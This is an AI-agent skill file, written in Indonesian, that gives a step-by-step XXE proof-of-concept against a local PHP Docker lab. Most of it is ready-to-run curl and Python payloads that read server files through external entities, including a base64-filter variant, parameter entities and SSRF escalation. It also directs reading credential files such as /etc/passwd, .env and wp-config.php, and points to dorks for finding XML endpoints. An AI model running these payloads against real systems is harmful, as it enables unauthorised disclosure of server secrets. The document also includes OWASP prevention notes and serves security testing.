---
name: hx-poc-xxe-file-read
description: 'Use when parser XML memproses external entity ke berkas.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: ["xxe", "xml", "php", "libxml", "file-read", "owasp"]
triggers: ["parser XML proses external entity", "baca /etc/passwd lewat XML", "endpoint terima application/xml", "LIBXML_NOENT file read"]
dependencies: ["docker", "curl", "base64", "php:8.2-apache"]
metadata:
  hermes:
    category: security
    tags: [xxe, xml, php, libxml, file-read, owasp]
    related_skills: [hx-poc-lfi-ke-rce, hx-ssrf-poc]
---

# XXE → pembacaan berkas lokal

Parser XML yang memproses `<!DOCTYPE ... <!ENTITY x SYSTEM "file:///...">` akan membuka berkas server
dan menempelkan isinya ke respons. Akar masalahnya bukan "XML diterima", tapi **entitas eksternal tidak
dimatikan** (`libxml_disable_entity_loader` usang, `LIBXML_NONET` cuma memblokir jaringan) — dan
`LIBXML_NOENT`/DTD validation yang justru menyalakannya kembali (CVE-2026-45071, CVE-2026-123824).

Lingkungan: Docker lokal (`php:8.2-apache`), tanpa dana, tanpa OOB wajib. Bukti sah: **isi berkas nyata**
di respons (mis. `/etc/hostname`), bukan sekadar 200 atau pesan error parser.

## When to use

- Endpoint menerima XML mentah: `Content-Type: application/xml|text/xml`, body SOAP/SAML/RSS/import,
  parameter `?xml=`, unggah `.xml`/`.xlsx`/`.svg`/`xliff`.
- Ada fungsi parse tanpa pengerasan: `simplexml_load_string`, `DOMDocument::loadXML`, `XMLReader::open`,
  `SimpleXMLElement`, `xml_parse`, `XDocument.Load`, `DocumentBuilderFactory`, `etree.iterparse`.
- Perlu membuktikan dampak confidential-disclosure, bukan cuma "ada DOCTYPE".

Bukan untuk: XML yang sudah `LIBXML_NONET` + entity loader mati (masih bisa file://, uji dulu),
atau SSRF murni tanpa pembacaan berkas.

## Prasyarat

- Docker + image `php:8.2-apache`; lab `xxe-lab` di `~/.hermes/labs/xxe-lab`, port `:8881`.
- `curl --version` dan `base64` (untuk varian filter).
- Endpoint target sudah diketahui menerima XML; kalau belum, tembak dulu dengan XML sah.

## Prosedur

1. Kirim XML sah sebagai baseline, simpan kode status + bentuk respons:
```bash
curl -s -m 10 -o /tmp/base.txt -w '%{http_code}\n' -X POST \
  -H 'Content-Type: application/xml' --data-binary '<order><id>7</id><item>kopi</item></order>' \
  http://127.0.0.1:8881/index.php; cat /tmp/base.txt
```
2. Tembak entitas berkas ke field yang dipantulkan; `file://` + path absolut:
```bash
printf '%s' '<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]>
<order><id>&xxe;</id><item>kopi</item></order>' > /tmp/xxe.xml
curl -s -m 10 -X POST -H 'Content-Type: application/xml' --data-binary @/tmp/xxe.xml \
  http://127.0.0.1:8881/index.php
```
3. Bila isi berkas memuat `<`, `&`, atau baris ganda yang memotong tag, bungkus dengan filter base64
   lalu dekode — ini juga bukti bahwa parser benar-benar membaca berkas, bukan menebak:
```bash
/usr/bin/python3 - <<'EOF'
import urllib.request, base64
p=b'<?xml version="1.0"?><!DOCTYPE o [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/etc/hostname">]><order><id>&x;</id><item>a</item></order>'
r=urllib.request.urlopen(urllib.request.Request("http://127.0.0.1:8881/index.php",data=p),timeout=10).read().decode()
b="".join(r.split("id=")[1].split("item=")[0].split()); print(b, repr(base64.b64decode(b).decode()))
EOF
```
4. Naikkan nilai: baca berkas konfigurasi/kredensial (`/etc/passwd`, `/var/www/html/.env`,
   `wp-config.php`), atau eskalasi ke SSRF bila `LIBXML_NONET` tidak dipasang:
```bash
printf '%s' '<?xml version="1.0"?><!DOCTYPE o [<!ENTITY x SYSTEM "http://127.0.0.1:8881/">]><order><id>&x;</id><item>a</item></order>' \
 | curl -s -m 10 -X POST -H 'Content-Type: application/xml' --data-binary @- http://127.0.0.1:8881/index.php | head -3
```
5. Uji parameter entity (dipakai bila isi berkas harus disisipkan ke dalam DTD, mis. blind/OOB) dan
   catat mana yang lolos:
```bash
printf '%s' '<?xml version="1.0"?><!DOCTYPE o [<!ENTITY % f SYSTEM "file:///etc/hostname"> %f;]><order><id>p</id><item>a</item></order>' \
 | curl -s -m 10 -o /dev/null -w '%{http_code}\n' -X POST -H 'Content-Type: application/xml' --data-binary @- http://127.0.0.1:8881/index.php
```
6. Simpan pasangan bukti: payload → baris respons berisi isi berkas → status; tulis ke laporan.
7. Bersihkan: `docker rm -f xxelab-web`.

## Kriteria bukti

- Isi berkas nyata muncul di respons (bukan `PARSE_ERROR`, bukan nama entitas mentah `&xxe;`).
- Kontrol negatif: XML tanpa DOCTYPE pada field yang sama → nilai asli (`7`), bukan isi berkas.
- Isi cocok dengan sumber: bandingkan dengan `docker exec xxelab-web cat /etc/hostname`.
- Status tetap 200 dan field lain utuh — 400/500 berarti payload salah bentuk, bukan temuan.

## Jebakan

- `simplexml_load_string($x)` **tanpa** `LIBXML_NOENT` tidak menyubstitusi entitas: output field kosong.
  Tambahkan `LIBXML_NOENT` (itu milik penyerang, bukan perbaikan).
- `LIBXML_NONET` **tidak** mematikan `file://` — sudah diuji: hostname tetap terbaca; ia hanya memblokir
  `http://`. Jangan bilang "aman" hanya karena NONET ada.
- Sejak libxml 2.9 `libxml_disable_entity_loader(true)` diabaikan untuk `file://`; cek perilaku, jangan asumsi.
- `--data-binary @file` wajib; `-d` membuang newline dan merusak DTD multi-baris.
- Isi berkas berisi `<`/`&` merusak well-formedness → pakai `php://filter/convert.base64-encode`.
- Menaruh entitas di atribut (`<id a="&x;">`) tidak selalu tersubstitusi di SimpleXML; taruh di text node.
- Bila respons memotong diri sendiri (self-reference ke endpoint), batasi dengan `| head -c 2000`.
- OWASP: tolak `DOCTYPE`; bila DTD wajib, matikan resolusi entitas eksternal + batasi ekspansi; XInclude dimatikan kecuali perlu.

## Verifikasi

- Ulangi langkah 2 dua kali; isi `/etc/hostname` harus sama persis di kedua respons.
- Kontrol negatif langkah 1: body tanpa DOCTYPE → `id=7`, tanpa isi hostname.
- Bandingkan hasil dengan `docker exec xxelab-web cat /etc/hostname` (harus identik).
- Varian base64 (langkah 3) harus mendekode ke string yang sama — membuktikan pembacaan, bukan refleksi.
- Uji `?xml=` (GET) maupun body POST: minimal satu jalur harus jalan agar klaim sah.

## Rujukan

- `references/lab-xxelab.md` — lab lengkap, perintah, dan pembersihan.
- `references/payload-xxe.md` — payload per parser/bahasa dan jalur eskalasi.
- `references/dorks.md` — pencarian endpoint XML (≤25 baris).
- `provenance.md` — CVE-2026-45071 / GHSA-5jff-8h8q-r5qx (osv.dev) + EDB 52703/52705, SHA, lisensi.

## Sumber diperiksa

- `https://www.php.net/manual/en/libxml.constants.php` — daftar konstanta libxml (`LIBXML_NOENT`, `LIBXML_NONET`, `LIBXML_NOXMLDECL`) dan catatan perilakunya (dibuka 2026-12-21).
- `https://github.com/OWASP/CheatSheetSeries/blob/master/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.md` — panduan pencegahan XXE per parser: tolak DOCTYPE, matikan entitas eksternal, batasi ekspansi; CWE-611 (dibuka 2026-12-21).
